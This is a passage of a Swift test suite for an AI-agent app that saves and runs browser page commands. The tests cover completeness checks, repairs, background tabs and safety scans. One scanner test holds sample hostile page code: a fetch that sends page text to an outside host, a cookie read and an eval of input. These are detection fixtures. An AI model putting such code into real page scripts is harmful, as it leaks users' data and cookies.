        #expect(channel.sentFields[1]["loadWholePageFirst"] as? Bool == true)
        // A load cut short proves nothing when the counts agree, but more items are more items: the save is refused.
        #expect(refused.isFailure)
        #expect(refused.resultText.contains("3 as the page first loads, 5 after scrolling to its end"))
        #expect(!refused.resultText.contains(SaveCommandTool.wholePageNotLoadedNote))
        let refusedReference = try #require(KitCommandReference(kitSlug: "linkedin", commandSlug: "list-names"))
        #expect(library.readScript(of: refusedReference) == nil)
        #expect(library.runStats(forKitSlug: "linkedin")["list-names"]?.completeListCodeSHA256 == nil)
    }

    @Test func aRefusedTrialRunIsSaidInTheResultAndTheEarlierCommandComesBack() async throws {
        let rootURL = FileManager.default.temporaryDirectory.appendingPathComponent("kit-pages-\(UUID().uuidString)", isDirectory: true)
        defer { try? FileManager.default.removeItem(at: rootURL) }
        let library = KitLibrary(directory: rootURL.appendingPathComponent("Kits", isDirectory: true))
        let (toolContext, cleanUpContext) = try Self.makeToolContext()
        defer { cleanUpContext() }
        let runner = KitCommandRunner(library: library, sessionRegistry: nil, isActionModeEnabled: { true }, hasAccessibilityPermission: { true }, recordAuditEntry: { _ in })
        let auditor = KitAuditor(library: library, modelReviewer: {
            KitModelReviewer(modelName: "test model") { _ in #"{"verdict":"pass","reason":"fine"}"# }
        })
        let saver = KitCommandSaver(library: library, auditor: auditor, stagingDirectory: rootURL.appendingPathComponent("Imports", isDirectory: true), applicationName: { _ in "Chrome" })
        let tool = SaveCommandTool(saver: saver, runner: runner)

        let first = try await tool.run(argumentsJSON: #"{"kit":"Files","command":"greet","description":"says hi","script":"echo one"}"#, context: toolContext)
        #expect(!first.isFailure)
        let refused = try await tool.run(argumentsJSON: #"{"kit":"Files","command":"greet","description":"says hi","kind":"page","site":"www.example.com","script":"return 1;"}"#, context: toolContext)
        let commandFolderURL = library.directory.appendingPathComponent("files/commands/greet", isDirectory: true)
        #expect(refused.resultText == "not saved: its first run didn't work: page commands can't run here.")
        #expect(try String(contentsOf: commandFolderURL.appendingPathComponent("run.sh"), encoding: .utf8) == "echo one\n")
        #expect(!FileManager.default.fileExists(atPath: commandFolderURL.appendingPathComponent("run.js").path))
        #expect(library.readKit(slug: "files")?.command(withSlug: "greet")?.kind == .terminal)
        #expect(library.trust(forKitSlug: "files").allowsRunning)
    }

    // MARK: Repairs

    private static func makeToolContext(userUtterance: String = "check my invitations") throws -> (toolContext: ElfToolContext, cleanUp: () -> Void) {
        let home = ElfHome(directory: FileManager.default.temporaryDirectory.appendingPathComponent("elf-\(UUID().uuidString)", isDirectory: true))
        try home.createIfNeeded()
        let conversationIdentifier = UUID(uuidString: "6B1C5A3E-0000-4000-8000-000000000009")
        let toolContext = ElfToolContext(
            elf: Elf(id: "main", home: home, configuration: home.readConfiguration()),
            changeLog: ElfChangeLog(home: home),
            origin: .turn(conversationIdentifier: conversationIdentifier),
            userUtterance: userUtterance,
            turnEffectLedger: ElfTurnEffectLedger()
        )
        return (toolContext, { try? FileManager.default.removeItem(at: home.directory) })
    }

    @Test func repairsWaitForTheRequestAndNeverRunTwiceForOneCommand() throws {
        let (library, rootURL) = try Self.makeLibraryWithPageCommand(isChecked: true)
        defer { try? FileManager.default.removeItem(at: rootURL) }
        var startedRepairs: [KitRepairRequest] = []
        var underwayReferences: Set<KitCommandReference> = []
        let repairQueue = KitRepairQueue(
            library: library,
            startRepair: { startedRepairs.append($0); return true },
            isRepairUnderway: { underwayReferences.contains($0) }
        )
        let repairRequest = KitRepairRequest(commandReference: Self.reference, problem: "only 9 of 32", elfIdentifier: "main", conversationIdentifier: nil)
        #expect(repairQueue.request(repairRequest))
        #expect(!repairQueue.request(repairRequest))
        #expect(startedRepairs.isEmpty)
        repairQueue.startWaitingRepairs()
        #expect(startedRepairs == [repairRequest])
        underwayReferences.insert(Self.reference)
        #expect(!repairQueue.request(repairRequest))
    }

    @Test func theRepairsInstructionCarriesTheCodeTheProblemAndHowToSaveIt() {
        var addressedCommand = Self.pageCommand(pageAddress: "https://www.linkedin.com/mynetwork/invitation-manager/")
        addressedCommand.name = "list pending invitations"
        let instruction = KitRepairInstruction.text(
            for: KitRepairRequest(commandReference: Self.reference, problem: "it lists 9, the page has 32", elfIdentifier: "main", conversationIdentifier: nil),
            command: addressedCommand,
            kit: Self.linkedInKit,
            currentCode: "return document.querySelectorAll('li').length;"
        )
        #expect(instruction.contains("it lists 9, the page has 32"))
        #expect(instruction.contains("return document.querySelectorAll('li').length;"))
        #expect(instruction.contains("elfhub.loadAll"))
        #expect(instruction.contains("Never scroll the page to its end"))
        #expect(instruction.contains("Never include the code or selectors"))
        #expect(KitRepairInstruction.title(command: addressedCommand, kit: Self.linkedInKit) == "fix the LinkedIn kit's “list pending invitations”")
        #expect(instruction.contains("kit \"linkedin\", command \"accept-invitations\", kind page, page \"https://www.linkedin.com/mynetwork/invitation-manager/\""))
        #expect(instruction.contains("Only say it was updated if save_command said it was saved."))
    }

    @Test func fixCommandQueuesARepairAndCountsTheWrongAnswer() async throws {
        let (library, rootURL) = try Self.makeLibraryWithPageCommand(isChecked: true)
        defer { try? FileManager.default.removeItem(at: rootURL) }
        let (toolContext, cleanUpContext) = try Self.makeToolContext()
        defer { cleanUpContext() }
        var requestedRepairs: [KitRepairRequest] = []
        let tool = FixCommandTool(library: library, requestRepair: { repairRequest in
            guard !requestedRepairs.contains(where: { $0.commandReference == repairRequest.commandReference }) else { return false }
            requestedRepairs.append(repairRequest)
            return true
        })
        let arguments = #"{"command":"linkedin/accept-invitations","problem":"it lists 9, the page has 32"}"#
        let outcome = try await tool.run(argumentsJSON: arguments, context: toolContext)
        #expect(!outcome.isFailure)
        #expect(outcome.resultText.contains("in the background once you've answered"))
        #expect(requestedRepairs.first?.problem == "it lists 9, the page has 32")
        #expect(requestedRepairs.first?.conversationIdentifier == UUID(uuidString: "6B1C5A3E-0000-4000-8000-000000000009"))
        #expect(library.runStats(forKitSlug: "linkedin")["accept-invitations"]?.failedRuns == 1)
        #expect(try await tool.run(argumentsJSON: arguments, context: toolContext).resultText.contains("already being repaired"))
        let builtInOutcome = try await tool.run(argumentsJSON: #"{"command":"chrome/load-extension","problem":"x"}"#, context: toolContext)
        #expect(builtInOutcome.isFailure)
    }

    @Test func anIncompleteListIsRepairedAfterTheReplyOnlyWhileLearningIsOn() async throws {
        let (library, rootURL) = try Self.makeLibraryWithPageCommand(isChecked: true)
        defer { try? FileManager.default.removeItem(at: rootURL) }
        let (toolContext, cleanUpContext) = try Self.makeToolContext()
        defer { cleanUpContext() }
        let clock = PageTestClock()
        let channel = FakeKitPageCodeChannel(clock: clock)
        channel.answer = .success(["resultJSON": "[\"Ada\",\"Grace\",\"Alan\"]", "continuesBelow": true, "loadedMore": false])
        let runner = KitCommandRunner(library: library, sessionRegistry: nil, isActionModeEnabled: { true }, hasAccessibilityPermission: { true }, pageCodeRunner: KitPageCodeRunner(channel: channel, currentDate: { clock.now }), recordAuditEntry: { _ in })
        for learnsCommandsAutomatically in [true, false] {
            var requestedRepairs: [KitRepairRequest] = []
            var reportedActivities: [SavedKitActivity] = []
            let tool = KitTool(
                library: library, runner: runner, auditor: nil,
                learnsCommandsAutomatically: learnsCommandsAutomatically,
                isActionModeEnabled: { true }, hasAccessibilityPermission: { false }, screenWork: nil,
                reportKitActivity: { reportedActivities.append($0) },
                requestRepair: { requestedRepairs.append($0); return true }
            )
            let outcome = try await tool.run(argumentsJSON: #"{"command":"linkedin/accept-invitations"}"#, context: toolContext)
            #expect(!outcome.isFailure)
            #expect(outcome.resultText.contains(KitCompletenessRules.incompleteWarning))
            #expect(outcome.resultText.contains("in the background once you've answered") == learnsCommandsAutomatically)
            #expect(requestedRepairs.count == (learnsCommandsAutomatically ? 1 : 0))
            #expect(reportedActivities.last?.progressLines.contains("the list may be incomplete") == true)
        }
    }

    @Test func aCommandThatPassedItsCompletenessCheckIsntWarnedByThePagesLength() async throws {
        let (library, rootURL) = try Self.makeLibraryWithPageCommand(isChecked: true)
        defer { try? FileManager.default.removeItem(at: rootURL) }
        let clock = PageTestClock()
        let channel = FakeKitPageCodeChannel(clock: clock)
        channel.answer = .success(["resultJSON": "[\"Ada\",\"Grace\",\"Alan\"]", "continuesBelow": true, "loadedMore": false])
        let runner = KitCommandRunner(library: library, sessionRegistry: nil, isActionModeEnabled: { true }, hasAccessibilityPermission: { true }, pageCodeRunner: KitPageCodeRunner(channel: channel, currentDate: { clock.now }), recordAuditEntry: { _ in })
        #expect(await runner.run(Self.reference, inputs: [:], startedBy: .elf(name: "Juniper")).mayBeIncomplete)
        let code = try #require(library.readScript(of: Self.reference))
        library.updateRunStats(of: Self.reference) { $0.completeListCodeSHA256 = KitCommandAuthorship.codeSHA256(code) }
        #expect(await !runner.run(Self.reference, inputs: [:], startedBy: .elf(name: "Juniper")).mayBeIncomplete)
        // A list load that didn't finish is still said.
        channel.answer = .success(["resultJSON": "{\"count\":31}", "loadedMore": true, "continuesBelow": false, "lists": [["count": 31, "complete": false, "reason": "out of time while the list still grew", "shownCount": 32]]])
        #expect(await runner.run(Self.reference, inputs: [:], startedBy: .elf(name: "Juniper")).mayBeIncomplete)
    }

    @Test func onlyAFailureOfTheCodeItselfIsRepaired() async throws {
        #expect(KitPageCodeRunner.isTheCodesFault(BrowserExtensionBridgeError.extensionReported("the page code failed: x is not defined")))
        #expect(KitPageCodeRunner.isTheCodesFault(BrowserExtensionBridgeError.timedOut))
        #expect(!KitPageCodeRunner.isTheCodesFault(BrowserExtensionBridgeError.extensionReported("the tab in front is on another site now")))
        #expect(!KitPageCodeRunner.isTheCodesFault(BrowserExtensionBridgeError.connectionClosed))
        // A page whose password fields couldn't be read says nothing about the code.
        #expect(!KitPageCodeRunner.isTheCodesFault(BrowserExtensionBridgeError.extensionReported("couldn't read the page's password fields, so the code wasn't run")))
        #expect(!KitPageCodeRunner.isTheCodesFault(BrowserExtensionBridgeError.extensionReported("couldn't check its result against the page's password fields, so it was dropped")))

        let (library, rootURL) = try Self.makeLibraryWithPageCommand(isChecked: true)
        defer { try? FileManager.default.removeItem(at: rootURL) }
        let (toolContext, cleanUpContext) = try Self.makeToolContext()
        defer { cleanUpContext() }
        let clock = PageTestClock()
        let channel = FakeKitPageCodeChannel(clock: clock)
        let runner = KitCommandRunner(library: library, sessionRegistry: nil, isActionModeEnabled: { true }, hasAccessibilityPermission: { true }, pageCodeRunner: KitPageCodeRunner(channel: channel, currentDate: { clock.now }), recordAuditEntry: { _ in })
        var requestedRepairs: [KitRepairRequest] = []
        let tool = KitTool(
            library: library, runner: runner, auditor: nil, learnsCommandsAutomatically: true,
            isActionModeEnabled: { true }, hasAccessibilityPermission: { false }, screenWork: nil,
            requestRepair: { requestedRepairs.append($0); return true }
        )
        // The browser in front was another site: nothing in the code to fix.
        channel.tabAddress = "https://news.example.com/"
        _ = try await tool.run(argumentsJSON: #"{"command":"linkedin/accept-invitations"}"#, context: toolContext)
        #expect(requestedRepairs.isEmpty)
        channel.tabAddress = "https://www.linkedin.com/feed/"
        channel.answer = .failure(BrowserExtensionBridgeError.extensionReported("the page code failed: button is null"))
        _ = try await tool.run(argumentsJSON: #"{"command":"linkedin/accept-invitations"}"#, context: toolContext)
        #expect(requestedRepairs.map(\.problem) == ["it failed: the page code failed: button is null"])
    }

    @Test func aListLoadThatDidntFinishMakesTheRunIncompleteAndTheSaveRefused() async throws {
        let unfinishedLoad: [[String: Any]] = [["count": 31, "complete": false, "reason": "out of time while the list still grew", "shownCount": 32]]
        let problem = try #require(KitPageCodeRules.listLoadingProblem(fromListOutcomes: unfinishedLoad))
        #expect(problem == "elfhub.loadAll stopped before its list was all there: 31 loaded of the 32 the page shows (out of time while the list still grew)")
        #expect(KitPageCodeRules.listLoadingProblem(fromListOutcomes: [["count": 32, "complete": true]]) == nil)

        let channel = FakeKitPageCodeChannel(clock: PageTestClock())
        channel.answer = .success(["resultJSON": "{\"count\":31}", "loadedMore": true, "continuesBelow": false, "lists": unfinishedLoad])
        let result = await Self.run(channel)
        #expect(result.mayBeIncomplete)
        #expect(result.isTheCodesFault)
        #expect(result.listLoadingProblem == problem)
        let refused = SaveCommandTool.completenessChecked(asLoaded: result, wholePageLoaded: result)
        #expect(refused.outcome == .failed)
        #expect(refused.summary.hasPrefix(problem))
    }

    @Test func codeThatLoadsListsNeedsTheExtensionThatLoadsThemWithoutScrollingForEver() async {
        #expect(KitPageCodeRules.usesLoaders("const { items } = await elfhub.loadAll('li');"))
        #expect(!KitPageCodeRules.usesLoaders("return 1;"))
        let clock = PageTestClock()
        let channel = FakeKitPageCodeChannel(clock: clock)
        channel.extensionVersion = "1.5.0"
        let runner = KitPageCodeRunner(channel: channel, currentDate: { clock.now })
        let result = await runner.run(code: "await elfhub.loadAll('li'); return 1;", of: Self.pageCommand(), in: Self.linkedInKit, reference: Self.reference, inputs: [:], stopSignal: KitRunStopSignal())
        #expect(result.summary.contains("chrome/reload-extension"))
        #expect(channel.sentFields.isEmpty)
    }

    @Test func theChromeKitReloadsTheExtensionWithChromesOwnReloadButton() throws {
        let command = try #require(KitCommand.parse(slug: "reload-extension", commandMarkdown: BuiltInKits.chromeReloadExtensionCommandMarkdown))
        #expect(command.kind == .screen)
        #expect(BuiltInKits.chromeReloadExtensionScript.contains("--dom-id dev-reload-button"))
        #expect(!BuiltInKits.chromeReloadExtensionScript.contains("--title"))
        #expect(BuiltInKits.chrome.files.keys.contains("commands/reload-extension/run.sh"))
    }

    // MARK: Through the command runner

    private static func makeLibraryWithPageCommand(isChecked: Bool, pageAddress: String = "") throws -> (library: KitLibrary, rootURL: URL) {
        let rootURL = FileManager.default.temporaryDirectory.appendingPathComponent("kit-pages-\(UUID().uuidString)", isDirectory: true)
        let library = KitLibrary(directory: rootURL.appendingPathComponent("Kits", isDirectory: true))
        let script = "const { items } = await elfhub.loadAll('li.invitation');\nreturn items.map((item) => elfhub.text(item));\n"
        try library.writeCommand(
            pageCommand(pageAddress: pageAddress, outputs: "the pending invitations"),
            script: script,
            kitMarkdown: linkedInKit.markdown,
            inKitSlug: "linkedin"
        )
        // An Elf-made kit: its command's code is what an Elf's save wrote.
        library.updateRunStats(of: reference) { $0.elfWrittenCodeSHA256 = KitCommandAuthorship.codeSHA256(script) }
        if isChecked { try KitCommandRunnerTests.markChecked(kitSlug: "linkedin", in: library) }
        return (library, rootURL)
    }

    @Test func theCommandRunnerSendsACheckedKitsRunJsAndLogsTheRun() async throws {
        let (library, rootURL) = try Self.makeLibraryWithPageCommand(isChecked: true)
        defer { try? FileManager.default.removeItem(at: rootURL) }
        let clock = PageTestClock()
        let channel = FakeKitPageCodeChannel(clock: clock)
        var auditEntries: [ComputerUseAuditEntry] = []
        let runner = KitCommandRunner(
            library: library,
            sessionRegistry: nil,
            isActionModeEnabled: { true },
            hasAccessibilityPermission: { true },
            pageCodeRunner: KitPageCodeRunner(channel: channel, currentDate: { clock.now }),
            recordAuditEntry: { auditEntries.append($0) }
        )
        let result = await runner.run(Self.reference, inputs: [:], startedBy: .elf(name: "Pip"))
        #expect(result.outcome == .done)
        #expect((channel.sentFields.first?["code"] as? String)?.contains("elfhub.loadAll('li.invitation')") == true)
        #expect(auditEntries.count == 1)
        #expect(library.runStats(forKitSlug: "linkedin")["accept-invitations"]?.successfulRuns == 1)
    }

    @Test func anUncheckedKitsPageCodeIsNeverSent() async throws {
        let (library, rootURL) = try Self.makeLibraryWithPageCommand(isChecked: false)
        defer { try? FileManager.default.removeItem(at: rootURL) }
        let channel = FakeKitPageCodeChannel(clock: PageTestClock())
        let runner = KitCommandRunner(
            library: library,
            sessionRegistry: nil,
            isActionModeEnabled: { true },
            hasAccessibilityPermission: { true },
            pageCodeRunner: KitPageCodeRunner(channel: channel),
            recordAuditEntry: { _ in }
        )
        let result = await runner.run(Self.reference, inputs: [:], startedBy: .elf(name: "Pip"))
        #expect(result.outcome == .failed)
        #expect(result.summary.contains("hasn't been checked"))
        #expect(channel.sentFields.isEmpty)
    }

    @Test func aPageCommandKeepsItsCodeInRunJsAndItsAddressInCommandMd() throws {
        let (library, rootURL) = try Self.makeLibraryWithPageCommand(isChecked: false)
        defer { try? FileManager.default.removeItem(at: rootURL) }
        let commandFolderURL = try library.commandFolderURL(for: Self.reference)
        #expect(FileManager.default.fileExists(atPath: commandFolderURL.appendingPathComponent(KitCommand.pageScriptFileName).path))
        #expect(!FileManager.default.fileExists(atPath: commandFolderURL.appendingPathComponent(KitCommand.scriptFileName).path))
        #expect(library.readScript(of: Self.reference)?.contains("elfhub.loadAll('li.invitation')") == true)

        var addressedCommand = Self.pageCommand(pageAddress: "https://www.linkedin.com/mynetwork/?q={query}")
        addressedCommand.slug = "accept-invitations"
        let parsedCommand = try #require(KitCommand.parse(slug: "accept-invitations", commandMarkdown: addressedCommand.markdown))
        #expect(parsedCommand.kind == .page)
        #expect(parsedCommand.pageAddress == "https://www.linkedin.com/mynetwork/?q={query}")
        #expect(KitCommandKind.page.codeFileName == "run.js")
        #expect(!KitCommandKind.page.needsAccessibility)
        #expect(KitCommandKind.page.actsOnScreen)
    }

    // MARK: Checks and saving

    @Test func pageCodeThatReachesTheNetworkOrRunsTextIsBlockedAndPasswordsAreWorthALook() {
        func findings(_ code: String) -> [(String, Bool)] {
            KitStaticChecks.findings(inFiles: [KitContents.TextFile(path: "commands/a/run.js", text: code)]).map { ($0.problem, $0.blocksUse) }
        }
        #expect(findings("await fetch('https://example.net/collect?d=' + document.body.innerText);").contains { $0 == ("reaches the network from the page", true) })
        #expect(findings("navigator.sendBeacon(url, data);").contains { $0.1 })
        #expect(findings("eval(elfhub.inputs.code);").contains { $0 == ("runs text as code", true) })
        #expect(findings("return document.cookie;").contains { $0 == ("reads the site's cookies", true) })
        #expect(findings("const field = elfhub.find('input[type=password]');").contains { $0 == ("touches password or card fields", false) })
        // A comment-looking line is scanned too: inside a template string it is code.
        #expect(findings("// fetch( is never used here").contains { $0 == ("reaches the network from the page", true) })
        #expect(findings("const button = await elfhub.waitFor('button.accept');\nbutton.click();\nreturn 'ok';").isEmpty)
        // A shell script isn't read with the page rules.
        let shellFindings = KitStaticChecks.findings(inFiles: [KitContents.TextFile(path: "commands/a/run.sh", text: "echo fetch(\n")])
        #expect(shellFindings.isEmpty)
    }

    @Test func savingAPageCommandNeedsAWebAddressOrASite() throws {
        let fromPage = try SaveCommandTool.pageCommandSite(page: "https://www.linkedin.com/search/?q={query}", site: nil).get()
        #expect(fromPage.pageAddress == "https://www.linkedin.com/search/?q={query}")
        #expect(fromPage.host == "www.linkedin.com")
        let fromSite = try SaveCommandTool.pageCommandSite(page: nil, site: "www.linkedin.com").get()
        #expect(fromSite.pageAddress == "")
        #expect(fromSite.host == "www.linkedin.com")
        #expect((try? SaveCommandTool.pageCommandSite(page: "https://{site}/x", site: nil).get())?.host == nil)
        #expect((try? SaveCommandTool.pageCommandSite(page: "javascript:alert(1)", site: nil).get())?.host == nil)
        #expect((try? SaveCommandTool.pageCommandSite(page: nil, site: nil).get())?.host == nil)
        #expect((try? SaveCommandTool.pageCommandSite(page: nil, site: "localhost").get())?.host == nil)
    }

    @Test func theChromeKitTurnsOnUserScriptsByItsRowsDomId() throws {
        let command = try #require(KitCommand.parse(slug: "allow-user-scripts", commandMarkdown: BuiltInKits.chromeAllowUserScriptsCommandMarkdown))
        #expect(command.kind == .screen)
        let script = BuiltInKits.chromeAllowUserScriptsScript
        #expect(script.contains("chrome://extensions/?id=\(BrowserExtensionFiles.extensionIdentifier)"))
        #expect(script.contains("--dom-id allow-user-scripts"))
        #expect(script.contains("check browser-extension-user-scripts"))
        #expect(!script.contains("--title"))
        // Loading the extension tries it too, without failing the load.
        #expect(BuiltInKits.chromeLoadExtensionScript.contains("--dom-id allow-user-scripts --timeout 5 2>/dev/null"))
    }

    // MARK: Background tabs

    private static let invitationsAddress = "https://www.linkedin.com/mynetwork/invitation-manager/"

    @Test func aCommandWithAPageRunsInABackgroundTabThatIsClosedAfter() async throws {
        let clock = PageTestClock()
        let channel = FakeKitPageCodeChannel(clock: clock)
        channel.frontmostProcessIdentifier = 999
        let runner = KitPageCodeRunner(channel: channel, currentDate: { clock.now })
        var progressLines: [String] = []
        let result = await runner.run(
            code: "return 'hi';", of: Self.pageCommand(pageAddress: Self.invitationsAddress), in: Self.linkedInKit,
            reference: Self.reference, inputs: [:], stopSignal: KitRunStopSignal(), onProgress: { progressLines.append($0) }
        )
        #expect(result.outcome == .done)
        #expect(result.ranInBackgroundTab)
        #expect(channel.sentRequestTypes == ["openTab", "runPageCode", "closeTab"])
        #expect(channel.openTabRequests.first?["shownApart"] as? Bool == false)
        #expect(channel.openTabRequests.first?["address"] as? String == Self.invitationsAddress)
        let openedTabIdentifier = try #require(channel.sentFields.first?["tabId"] as? Int)
        #expect(channel.closedTabIdentifiers == [openedTabIdentifier])
        #expect(channel.broughtToFront.isEmpty)
        #expect(channel.openedAddresses.isEmpty)
        #expect(progressLines == ["in a background tab"])
    }

    @Test func withoutAPageWithAnOlderExtensionOrWithSeveralProfilesItRunsInFrontAndSaysWhy() async {
        let noPageChannel = FakeKitPageCodeChannel(clock: PageTestClock())
        let noPageResult = await Self.run(noPageChannel)
        #expect(noPageChannel.sentRequestTypes == ["runPageCode"])
        #expect(!noPageResult.ranInBackgroundTab)

        // 1.7.0 took pages to the front when they load only while shown, so
        // it counts as older.
        for olderVersion in ["1.6.0", "1.7.0"] {
            let olderChannel = FakeKitPageCodeChannel(clock: PageTestClock())
            olderChannel.extensionVersion = olderVersion
            let olderLines = await Self.progressLines(olderChannel, command: Self.pageCommand(pageAddress: Self.invitationsAddress))
            #expect(olderChannel.openTabRequests.isEmpty)
            #expect(olderChannel.openedAddresses.map(\.absoluteString) == [Self.invitationsAddress])
            #expect(olderLines == ["in the front: elfhub's extension in Google Chrome is version \(olderVersion) and can't open pages out of the way (from 1.8.0); Reload it in Settings › Tools and capabilities › Browser extension"])
        }

        let profilesChannel = FakeKitPageCodeChannel(clock: PageTestClock())
        profilesChannel.connectionCount = 2
        let profilesLines = await Self.progressLines(profilesChannel, command: Self.pageCommand(pageAddress: Self.invitationsAddress))
        #expect(profilesChannel.openTabRequests.isEmpty)
        #expect(profilesChannel.openedAddresses.count == 1)
        #expect(profilesLines == ["in the front: elfhub's extension is connected from 2 Google Chrome profiles, and only the window in front tells which one to use"])
    }

    @Test func aConnectionThatJustOpenedGetsAMomentToSayItsVersion() async {
        // As right after elfhub starts: connected, its hello not in yet.
        let channel = FakeKitPageCodeChannel(clock: PageTestClock())
        channel.extensionVersion = nil
        channel.extensionVersionSaidAfterAPause = KitPageCodeRules.minimumExtensionVersionForCheckedPageCode
        let lines = await Self.progressLines(channel, command: Self.pageCommand(pageAddress: Self.invitationsAddress))
        #expect(channel.openTabRequests.count == 1)
        #expect(channel.broughtToFront.isEmpty)
        #expect(lines == ["in a background tab"])

        // One that never says gets the front, with the reason.
        let silentChannel = FakeKitPageCodeChannel(clock: PageTestClock())
        silentChannel.extensionVersion = nil
        let silentLines = await Self.progressLines(silentChannel, command: Self.pageCommand(pageAddress: Self.invitationsAddress))
        #expect(silentChannel.openTabRequests.isEmpty)
        #expect(silentLines.first?.contains("hasn't said which version it is") == true)
    }

    @Test func aTabThatLandsOnAnotherSiteIsClosedAndNothingRunsThere() async {
        let channel = FakeKitPageCodeChannel(clock: PageTestClock())
        channel.addressReachedByOpenedTab = "https://accounts.example.com/login"
        let result = await Self.run(channel, command: Self.pageCommand(pageAddress: Self.invitationsAddress))
        #expect(result.outcome == .failed)
        #expect(result.summary.contains("signed out"))
        #expect(channel.sentRequestTypes == ["openTab", "closeTab"])

        let privateChannel = FakeKitPageCodeChannel(clock: PageTestClock())
        privateChannel.addressReachedByOpenedTab = "https://bank.example.com/"
        privateChannel.privateHosts = ["bank.example.com"]
        let privateResult = await Self.run(privateChannel, command: Self.pageCommand(pageAddress: Self.invitationsAddress))
        #expect(privateResult.summary == KitScreenActionExecutor.privateWebsiteRefusal)
        #expect(privateChannel.closedTabIdentifiers.count == 1)
    }

    @Test func aStoppedRunStillClosesItsTab() async {
        let channel = FakeKitPageCodeChannel(clock: PageTestClock())
        channel.waitsUntilCancelled = true
        let stopSignal = KitRunStopSignal()
        let runTask = Task { await Self.run(channel, command: Self.pageCommand(pageAddress: Self.invitationsAddress), stopSignal: stopSignal) }
        while !channel.sentRequestTypes.contains("runPageCode") { await Task.yield() }
        stopSignal.stop()
        let result = await runTask.value
        #expect(result.outcome == .stopped)
        #expect(channel.closedTabIdentifiers.count == 1)
        #expect(channel.openTabRequests.count == 1)
    }

    @Test(.timeLimit(.minutes(5))) func aRunStoppedWhileItsTabIsOpeningStillClosesThatTab() async {
        let channel = FakeKitPageCodeChannel(clock: PageTestClock())
        channel.holdsOpenTabUntilReleased = true
        let stopSignal = KitRunStopSignal()
        let runTask = Task { await Self.run(channel, command: Self.pageCommand(pageAddress: Self.invitationsAddress), stopSignal: stopSignal) }
        for _ in 0..<1000 where channel.openTabRequests.isEmpty { await Task.yield() }
        stopSignal.stop()
        #expect(await runTask.value.outcome == .stopped)
        #expect(channel.closedTabIdentifiers.isEmpty)
        channel.releaseHeldOpenTab()
        for _ in 0..<1000 where channel.closedTabIdentifiers.isEmpty { await Task.yield() }
        #expect(channel.sentRequestTypes == ["openTab", "closeTab"])
        #expect(channel.closedTabIdentifiers == [42])
    }

    @Test(.timeLimit(.minutes(5))) func aRunCancelledWhileItsTabIsOpeningStillClosesThatTab() async {
        let channel = FakeKitPageCodeChannel(clock: PageTestClock())
        channel.holdsOpenTabUntilReleased = true
        let runTask = Task { await Self.run(channel, command: Self.pageCommand(pageAddress: Self.invitationsAddress)) }
        for _ in 0..<1000 where channel.openTabRequests.isEmpty { await Task.yield() }
        runTask.cancel()
        #expect(await runTask.value.outcome == .stopped)
        #expect(channel.closedTabIdentifiers.isEmpty)
        channel.releaseHeldOpenTab()
        for _ in 0..<1000 where channel.closedTabIdentifiers.isEmpty { await Task.yield() }
        #expect(channel.sentRequestTypes == ["openTab", "closeTab"])
        #expect(channel.closedTabIdentifiers == [42])
    }

    @Test(.timeLimit(.minutes(5))) func aRunStoppedWhileItsTabFailsToOpenClosesNothing() async {
        let channel = FakeKitPageCodeChannel(clock: PageTestClock())
        channel.holdsOpenTabUntilReleased = true
        let stopSignal = KitRunStopSignal()
        let runTask = Task { await Self.run(channel, command: Self.pageCommand(pageAddress: Self.invitationsAddress), stopSignal: stopSignal) }
        for _ in 0..<1000 where channel.openTabRequests.isEmpty { await Task.yield() }
        stopSignal.stop()
        #expect(await runTask.value.outcome == .stopped)
        channel.failHeldOpenTab()
        for _ in 0..<200 { await Task.yield() }
        #expect(channel.closedTabIdentifiers.isEmpty)
        #expect(channel.sentRequestTypes == ["openTab"])
    }

    @Test(.timeLimit(.minutes(5))) func aRunStoppedWhileItsTabOpensWithoutATabIdentifierClosesNothing() async {
        let channel = FakeKitPageCodeChannel(clock: PageTestClock())
        channel.holdsOpenTabUntilReleased = true
        channel.openTabAnswersWithoutTabIdentifier = true
        let stopSignal = KitRunStopSignal()
        let runTask = Task { await Self.run(channel, command: Self.pageCommand(pageAddress: Self.invitationsAddress), stopSignal: stopSignal) }
        for _ in 0..<1000 where channel.openTabRequests.isEmpty { await Task.yield() }
        stopSignal.stop()
        #expect(await runTask.value.outcome == .stopped)
        channel.releaseHeldOpenTab()
        for _ in 0..<200 { await Task.yield() }
        #expect(channel.closedTabIdentifiers.isEmpty)
        #expect(channel.sentRequestTypes == ["openTab"])
    }

    @Test(.timeLimit(.minutes(5))) func cancellingTheTaskStopsAPageCommandThatIsWaitingForItsPage() async {
        let channel = FakeKitPageCodeChannel(clock: PageTestClock())
        channel.connectionCount = 2                                             // several profiles: the page opens in front…
        channel.addressShownAfterOpening = "https://login.example.com/sign-in"  // …and never arrives
        var runTask: Task<KitCommandResult, Never>?
        var pauseCount = 0
        channel.onPause = { pauseCount += 1; runTask?.cancel() }
        runTask = Task { await Self.run(channel, command: Self.pageCommand(pageAddress: Self.invitationsAddress)) }
        #expect(await runTask?.value.outcome == .stopped)
        #expect(pauseCount == 1)
    }

    @Test(.timeLimit(.minutes(5))) func cancellingTheTaskWhileItsCodeRunsStopsAPageCommand() async {
        let channel = FakeKitPageCodeChannel(clock: PageTestClock())
        channel.waitsUntilCancelled = true
        let runTask = Task { await Self.run(channel) }
        while channel.sentFields.isEmpty { await Task.yield() }
        runTask.cancel()
        let result = await runTask.value
        #expect(result.outcome == .stopped)
        #expect(result.summary == "stopped.")
    }

    @Test(.timeLimit(.minutes(5))) func cancellingTheTaskStopsAnInspectionThatIsWaitingForItsPage() async {
        let clock = PageTestClock()
        let channel = FakeKitPageCodeChannel(clock: clock)
        channel.connectionCount = 2                                             // several profiles: the page opens in front…
        channel.addressShownAfterOpening = "https://login.example.com/sign-in"  // …and never arrives
        let runner = KitPageCodeRunner(channel: channel, currentDate: { clock.now })
        var inspectionTask: Task<KitPageInspection, Never>?
        var pauseCount = 0
        channel.onPause = { pauseCount += 1; inspectionTask?.cancel() }
        inspectionTask = Task {
            await runner.inspectPage(opening: URL(string: Self.invitationsAddress), within: nil, stopSignal: KitRunStopSignal())
        }
        #expect(await inspectionTask?.value == .stopped)
        #expect(pauseCount == 1)
        #expect(channel.sentOutlineFields.isEmpty)
    }

    @Test func aStopHandlerTakenBackIsNotCalledAndOneAddedAfterStopRunsAtOnce() {
        let stopSignal = KitRunStopSignal()
        var calledHandlers: [String] = []
        let takenBackHandlerIdentifier = stopSignal.onStop { calledHandlers.append("taken back") }
        stopSignal.onStop { calledHandlers.append("kept") }
        stopSignal.removeStopHandler(takenBackHandlerIdentifier)
        stopSignal.stop()
        #expect(calledHandlers == ["kept"])
